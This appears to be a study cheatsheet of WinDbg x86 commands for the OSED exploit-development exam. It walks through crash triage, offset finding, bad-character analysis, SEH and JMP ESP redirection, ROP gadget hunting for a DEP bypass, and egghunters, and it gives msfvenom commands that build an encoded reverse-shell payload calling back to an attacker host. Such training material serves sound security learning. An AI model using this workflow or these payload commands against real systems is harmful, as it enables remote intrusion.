# WinDbg x86 Command Reference - OSED / EXP-301

A working cheatsheet for Windows user-mode exploit development in WinDbg (x86). Organized by task so you can jump straight to what you need during the exam. Every technique here uses **native WinDbg commands** or **external tools available on Kali Linux** - no third-party debugger plugins. All commands assume 32-bit debugging unless noted.

> Tip: Set up a workspace once and save it (`File > Save Workspace`) so you don't waste exam time re-configuring symbols and windows.

---

## Table of Contents

1. [Session Setup](#1-session-setup)
2. [Execution Control](#2-execution-control)
3. [Registers & Flags](#3-registers--flags)
4. [Memory Display](#4-memory-display)
5. [Editing Memory](#5-editing-memory)
6. [Disassembly](#6-disassembly)
7. [Breakpoints](#7-breakpoints)
8. [Stack & Call Analysis](#8-stack--call-analysis)
9. [Searching Memory (`s`)](#9-searching-memory-s)
10. [Modules & Protections](#10-modules--protections-finding-what-to-abuse)
11. [Exceptions & Crash Triage](#11-exceptions--crash-triage)
12. [SEH Overwrite Workflow](#12-seh-overwrite-workflow)
13. [Bad Character Analysis (manual)](#13-bad-character-analysis-manual)
14. [Pattern Create / Offset (Kali tools)](#14-pattern-create--offset-kali-tools)
15. [Finding `JMP ESP` / Register Jumps (manual)](#15-finding-jmp-esp--register-jumps-manual)
16. [DEP Bypass / ROP (manual gadget hunting)](#16-dep-bypass--rop-manual-gadget-hunting)
17. [Egghunter Workflow (manual)](#17-egghunter-workflow-manual)
18. [Shellcode Generation (Kali)](#18-shellcode-generation-kali)
19. [Extensions Quick Reference (native WinDbg)](#19-extensions-quick-reference-native-windbg)
20. [Scripting, Logging & Aliases (native WinDbg)](#20-scripting-logging--aliases-native-windbg)
- [Fast Crash-to-Control Playbook](#fast-crash-to-control-playbook)

---

## 1. Session Setup

| Command | Purpose |
|---|---|
| `windbg -I` | Register WinDbg as the postmortem/default debugger |
| `File > Open Executable` / `windbg app.exe args` | Launch a target under the debugger |
| `File > Attach to Process` / `windbg -p <PID>` | Attach to a running process |
| `windbg -premote npipe:server=...,pipe=...` | Remote/kernel-net debugging |
| `.restart` | Restart the debugged process |
| `q` | Quit the debugger |
| `.cls` | Clear the command window |

### Symbols
```
.sympath SRV*c:\symbols*https://msdl.microsoft.com/download/symbols
.symfix c:\symbols          ; shortcut for the MS symbol server
.reload /f                  ; force reload of all symbols
.reload /f module.dll       ; reload a single module
!sym noisy                  ; verbose symbol loading (debug path issues)
ld <module>                 ; load symbols for a specific module
```

---

## 2. Execution Control

| Command | Meaning |
|---|---|
| `g` | Go (run) |
| `g <addr>` | Run until address |
| `p` | Step over |
| `t` | Step into (trace) |
| `pt` | Step to next `ret` |
| `gu` | Go up - run until current function returns |
| `pa <addr>` | Step until address (over calls) |
| `ta <addr>` | Trace until address (into calls) |
| `wt` | Watch and trace - profile a call tree |
| `.` | Show current instruction |
| `~` | List threads |
| `~<n>s` | Switch to thread n |
| `~*` | Apply command to all threads (e.g. `~*k`) |
| `Ctrl+Break` | Break into a running target |

---

## 3. Registers & Flags

```
r                   ; dump all registers
r eax               ; show one register
r eax=41414141      ; set a register value
r $ip=<addr>        ; set instruction pointer (also: r eip=...)
rF                  ; show floating point registers
rM 0x1              ; set register output mask
```

Pseudo-registers useful in scripts/breakpoints: `$ip` (EIP), `$sp` (ESP), `$ra` (return addr), `$retreg` (EAX), `$teb`, `$peb`, `$exp` (last exception addr).

Flags: `ZF PF AF SF CF OF DF` shown in the register dump (e.g. `zr` = zero flag set).

---

## 4. Memory Display

| Command | Displays |
|---|---|
| `db <addr>` | Bytes + ASCII |
| `dc <addr>` | DWORDs + ASCII |
| `dd <addr>` | DWORDs |
| `dw <addr>` | WORDs |
| `dq <addr>` | QWORDs |
| `da <addr>` | ASCII string |
| `du <addr>` | Unicode string |
| `dds <addr>` | DWORDs with symbol resolution (great for stack/ROP) |
| `dps <addr>` | Pointer-sized with symbols |
| `poi(<addr>)` | Dereference pointer at addr |

Length control: `dd esp L20` (show 0x20 DWORDs), `db eax L100`.
Range form: `db <start> <end>`.

```
dd esp L40          ; inspect 0x40 dwords at the stack pointer
dds esp L40         ; same, resolving any addresses to symbols
db eip L20          ; raw bytes at EIP
```

---

## 5. Editing Memory

```
eb <addr> 90 90 90       ; write bytes (NOP sled)
ed <addr> 41414141       ; write a dword
ew <addr> 9090           ; write a word
ea <addr> "AAAA"         ; write an ASCII string
eu <addr> "AAAA"         ; write a Unicode string
f <range> <pattern>      ; fill a range: f 0012f000 L100 90
```

---

## 6. Disassembly

```
u eip                 ; disassemble at EIP
u eip L20             ; disassemble 0x20 instructions
u <addr1> <addr2>     ; disassemble a range
uf <addr>             ; disassemble the whole function
ub <addr>             ; disassemble backwards (preceding instructions)
u kernel32!VirtualProtect   ; disassemble a named function
r $ip; u @$ip         ; quick "where am I + what's next"
```

---

## 7. Breakpoints

### Software breakpoints
```
bp <addr>              ; set breakpoint
bp module!func         ; break on a symbol
bu module!func         ; deferred (unresolved) breakpoint - survives reload
bl                     ; list breakpoints
bc *                   ; clear all breakpoints (bc <n> for one)
bd <n> / be <n>        ; disable / enable
bp <addr> "command;g"  ; conditional command list (auto-run + continue)
```

### Hardware breakpoints (essential when memory is copied/executed)
```
ba r4 <addr>     ; break on READ of 4 bytes at addr
ba w4 <addr>     ; break on WRITE
ba e1 <addr>     ; break on EXECUTE (1 byte) - catch when your buffer runs
```
`ba` uses debug registers (max 4). Perfect for catching the moment shellcode/egg executes or a controlled buffer is accessed.

---

## 8. Stack & Call Analysis

```
k                 ; call stack
kb                ; call stack with first 3 args
kp / kP           ; call stack with full args (needs symbols)
kv                ; verbose (FPO/frame info)
knL               ; number the frames
.frame <n>        ; switch to frame n
dds esp L80       ; raw stack walk with symbol resolution
!teb              ; Thread Environment Block (StackBase/StackLimit)
```

---

## 9. Searching Memory (`s`)

The `s` command is central to bad-char analysis, egg location, and gadget hunting - and it's your primary manual tool in place of any plugin.

```
s -b <start> L<len> <bytes>     ; byte search
s -a <start> L<len> "string"    ; ASCII string search
s -u <start> L<len> "string"    ; Unicode search
s -d <start> L<len> <dword>     ; dword search
```
Search all committed memory (`L?` allows a large range):
```
s -b 0 L?80000000 90 90 90 90   ; find NOP sleds anywhere
```
Find your egg tag (egghunter workflow):
```
s -a 0 L?80000000 "w00tw00t"
```
Find a specific opcode (e.g. `jmp esp` = FF E4) inside a module's range:
```
s -b <mod_start> <mod_end> ff e4
```
Get a module's start/end for the range above from `lm m <name>` (see §10).

---

## 10. Modules & Protections (finding what to abuse)

```
lm                   ; list loaded modules (gives base + end address)
lm m <name>          ; filter by name - read start/end for your s -b range
lmf                  ; list with full path
!dh <module>         ; dump PE headers (look at DllCharacteristics for ASLR/DEP)
!dh -f <module>      ; full header dump
!lmi <module>        ; module info summary
.imgscan             ; scan memory for PE images
```
Read `DllCharacteristics` in `!dh`:
- `0x40 DYNAMIC_BASE` present → ASLR enabled. **Absent → module is a candidate for reliable addresses / ROP.**
- `0x100 NX_COMPAT` → DEP enabled.
- `0x400 NO_SEH` → no SEH (matters for SEH-overwrite strategy).

Check protection of a specific address (DEP/RX state):
```
!vprot <addr>        ; shows Protect (PAGE_EXECUTE_READWRITE etc.) + State
!address <addr>      ; region info: type, protection, usage
!address            ; full memory map
```

---

## 11. Exceptions & Crash Triage

```
sx                   ; list exception/event handling settings
sxe av               ; break on access violation (first-chance)
sxe -c "kb" av       ; run kb when AV fires
sxd <event>          ; disable handling of an event
.exr -1              ; display the last exception record
.ecxr                ; switch context to the exception context
!analyze -v          ; automated crash analysis (verbose)
.lastevent           ; show the last debug event
```
Typical EIP-overwrite check after crash:
```
r eip                ; is it 41414141 / your pattern?
dd esp L40           ; what's under ESP?
!exchain             ; where's the SEH chain?
```

---

## 12. SEH Overwrite Workflow

```
!exchain              ; display the current SEH chain
                      ;  -> after overwrite, look for 41414141 / your bytes
```
When the exception fires and you've overwritten the handler:
1. `!exchain` - confirm handler = your controlled value.
2. Find a `POP r32; POP r32; RET` gadget in a non-SEH, non-ASLR module. Get the module range from `lm m <name>`, then search manually:
   ```
   s -b <mod_start> <mod_end> 5? 5? c3
   ```
   The `5? 5?` wildcards match the single-byte `POP r32` opcodes (`58`–`5F`), and `c3` is `RET`. Verify each hit with `u <addr>` to confirm it's a clean POP POP RET and contains no bad chars.
3. Set the overwritten handler to that gadget; the next-SEH (`nSEH`) dword becomes a short jump (`EB 06`, i.e. `jmp +8`) over the handler into your payload.
4. `bp <gadget>` then pass the exception (`g`) to verify control lands on nSEH, then on your buffer.

Pass a first-chance exception to the app's handler to test:
```
g                    ; or gh (handled) / gn (not handled)
```

---

## 13. Bad Character Analysis (manual)

Compare your sent buffer in memory against the intended byte array to spot mangled, truncated, or dropped chars.

Generate a full byte array on Kali to send in your buffer:
```bash
# quick one-liner: \x01 through \xff (drop \x00 and any known-bad up front)
python3 -c 'import sys; sys.stdout.write("".join(chr(x) for x in range(1,256)))' | xxd
```
Then in WinDbg, dump the received buffer and walk it byte by byte:
```
db <buffer_addr> L120        ; dump the received buffer + ASCII
db <buffer_addr> L120        ; re-dump after each test round
```
Read the sequence `01 02 03 ... ff` in order. A byte is **bad** if it is:
- **missing** (the sequence skips it),
- **truncated** (the buffer stops early right after it),
- **mangled/duplicated** (the following bytes are corrupted).

Remove each bad byte from your array, resend, and repeat until the full run appears intact in memory. Always test `\x00` (null), and for line/text protocols also suspect `\x0a` (LF), `\x0d` (CR), and sometimes `\x20`/`\xff`.

Tip: diff efficiently by lining up the `db` output against your known sequence - the first divergence is your first bad char.

---

## 14. Pattern Create / Offset (Kali tools)

Use the Metasploit pattern utilities on Kali to find the exact offset to EIP.

```bash
# Kali
msf-pattern_create -l 2000                 # generate a cyclic pattern
/usr/share/metasploit-framework/tools/exploit/pattern_create.rb -l 2000   # full path form

# after the crash, take the EIP value from WinDbg (r eip) and query it:
msf-pattern_offset -l 2000 -q 41326b41
/usr/share/metasploit-framework/tools/exploit/pattern_offset.rb -l 2000 -q 41326b41
```
In WinDbg, read the value to feed back:
```
r eip                ; e.g. 41326b41 - pass this to msf-pattern_offset -q
.formats 41326b41    ; sanity-check the little-endian byte order
```
Confirm control after setting your offset by placing `42424242` at the EIP position and checking `r eip` = `42424242`.

---

## 15. Finding `JMP ESP` / Register Jumps (manual)

Pick a suitable module (non-ASLR from §10), get its range via `lm m <name>`, then search for the opcode:
```
s -b <mod_start> <mod_end> ff e4     ; jmp esp
s -b <mod_start> <mod_end> 54 c3     ; push esp ; ret
s -b <mod_start> <mod_end> ff d4     ; call esp
```
Verify each candidate and check it's free of bad chars:
```
u <hit_addr>         ; confirm the instruction
.formats <hit_addr>  ; check the address bytes against your bad-char list
```
For other registers, substitute the opcode (`jmp eax` = `ff e0`, `jmp ebx` = `ff e3`, etc.).

---

## 16. DEP Bypass / ROP (manual gadget hunting)

When `!dh`/`!vprot` show DEP (`NX_COMPAT` / non-executable stack), build a ROP chain to call `VirtualProtect` or `VirtualAlloc` and mark your shellcode executable.

Find gadgets manually inside a non-ASLR module range (from `lm m <name>`):
```
s -b <mod_start> <mod_end> 58 c3       ; pop eax ; ret
s -b <mod_start> <mod_end> 59 c3       ; pop ecx ; ret
s -b <mod_start> <mod_end> 5a c3       ; pop edx ; ret
s -b <mod_start> <mod_end> 5b c3       ; pop ebx ; ret
s -b <mod_start> <mod_end> 94 c3       ; xchg eax,esp ; ret
s -b <mod_start> <mod_end> 93 c3       ; xchg eax,ebx ; ret
s -b <mod_start> <mod_end> ff d0       ; call eax
s -b <mod_start> <mod_end> c3          ; bare ret (alignment/padding)
```
Resolve the API address you'll call:
```
u kernel32!VirtualProtect            ; or: ln kernel32!VirtualProtect for the address
dds kernel32!VirtualProtect L1
```
Inspect and single-step the chain as it executes:
```
dds esp L40          ; each dword resolved - verify gadget order on the stack
ba e1 <first_gadget> ; break on execute to enter the chain
t                    ; single-step through gadgets, watching registers with r
```
Confirm the page became executable after your `VirtualProtect` call:
```
!vprot <shellcode_addr>     ; expect PAGE_EXECUTE_READWRITE
```
For building the raw chain, note each gadget's address and the values to `pop` into registers; assemble the stack layout in your exploit script.

---

## 17. Egghunter Workflow (manual)

Use a known egghunter stub (e.g. the classic 32-byte `NtDisplayString`/`NtAccessCheckAndAuditAlarm` variants documented in Skape's "Safely Searching Process Virtual Address Space"). Tag your payload with a doubled 8-byte egg (e.g. `w00tw00t`) placed immediately before the shellcode.

Verify the egg is present in memory and watch execution transfer:
```
s -a 0 L?80000000 "w00t"      ; confirm the egg (and payload) landed in memory
ba e1 <shellcode_start>       ; catch the moment execution reaches the payload
db <shellcode_start> L40      ; sanity-check the shellcode bytes at the target
```
The doubled tag (`w00tw00t`) prevents the hunter from matching its own copy of the egg.

---

## 18. Shellcode Generation (Kali)

```bash
# reverse shell, x86, exclude bad chars found in §13
msfvenom -p windows/shell_reverse_tcp LHOST=<ip> LPORT=443 \
  -f python -v shellcode -b "\x00\x0a\x0d" -e x86/shikata_ga_nai

# raw bytes to a file (for a socket/egghunter payload)
msfvenom -p windows/shell_reverse_tcp LHOST=<ip> LPORT=443 \
  -f raw -b "\x00\x0a\x0d" -o shell.bin

# calc.exe smoke-test payload
msfvenom -p windows/exec CMD=calc.exe -f c -b "\x00\x0a\x0d"
```
Common flags: `-f` output format (`c`, `python`, `raw`, `hex`), `-b` bad chars, `-e` encoder, `-v` variable name, `-a x86 --platform windows`. Verify the encoded output contains none of your bad chars before sending.

---

## 19. Extensions Quick Reference (native WinDbg)

| Command | Use |
|---|---|
| `!teb` | Thread Environment Block (stack limits, PEB ptr) |
| `!peb` | Process Environment Block (modules, image base) |
| `!address` | Full virtual memory map |
| `!vprot <addr>` | Page protection for an address |
| `!exchain` | SEH chain |
| `!analyze -v` | Automated crash analysis |
| `!dh <mod>` | PE headers (ASLR/DEP flags) |
| `!heap` | Heap details |
| `!handle` | Open handles |
| `ln <addr>` | Nearest symbol to an address |
| `.formats <val>` | Show a value in hex/dec/binary/ASCII/time |

`.formats` is handy for endianness sanity checks:
```
.formats 41326b41     ; confirm little-endian byte order of an EIP value
```

---

## 20. Scripting, Logging & Aliases (native WinDbg)

```
.logopen c:\out\session.txt   ; start logging the session
.logclose
.printf "EIP = %p\n", @eip    ; formatted output
? <expr>                      ; evaluate an expression (e.g. ? esp+10)
?? <C++expr>                  ; evaluate a C++ expression
aS eip r$ip                   ; define an alias
$$>< c:\script.wds            ; run a WinDbg script file
```
Common breakpoint-with-logging pattern:
```
bp module!recv "dd esp L4; g"     ; log args every time recv is hit, keep running
```

---

## Fast Crash-to-Control Playbook

1. **Crash it.** `sxe av`, send buffer, catch the AV.
2. **Read state.** `r eip`, `dd esp L40`, `!exchain`.
3. **Find offset.** Send an `msf-pattern_create` buffer → crash → `msf-pattern_offset -q <eip>`.
4. **Confirm control.** Retest with `42424242` at the EIP offset → `r eip` = `42424242`.
5. **Bad chars.** Send a `\x01`–`\xff` array → `db <buf> L120` → diff and remove bad bytes (§13).
6. **Redirect.** `s -b <mod_start> <mod_end> ff e4` for `jmp esp` (or `5? 5? c3` POP POP RET for SEH), verify with `u`.
7. **Space/stage.** Check available buffer under ESP with `dd esp`; use an egghunter if space is cramped.
8. **DEP?** `!dh` / `!vprot` → if NX, hand-build a ROP chain via `s -b` gadget hunting (§16).
9. **Shellcode.** `msfvenom ... -b "<badchars>"` → place in buffer.
10. **Land it.** `ba e1 <payload>` to verify execution reaches shellcode, then remove BPs and `g`.

---

*Reference for OSED / EXP-301 study and authorized testing only. Uses only native WinDbg commands and standard Kali tooling. Commands target 32-bit user-mode debugging; some flags differ under x64 (`dq`, `rax`, WOW64 considerations).*
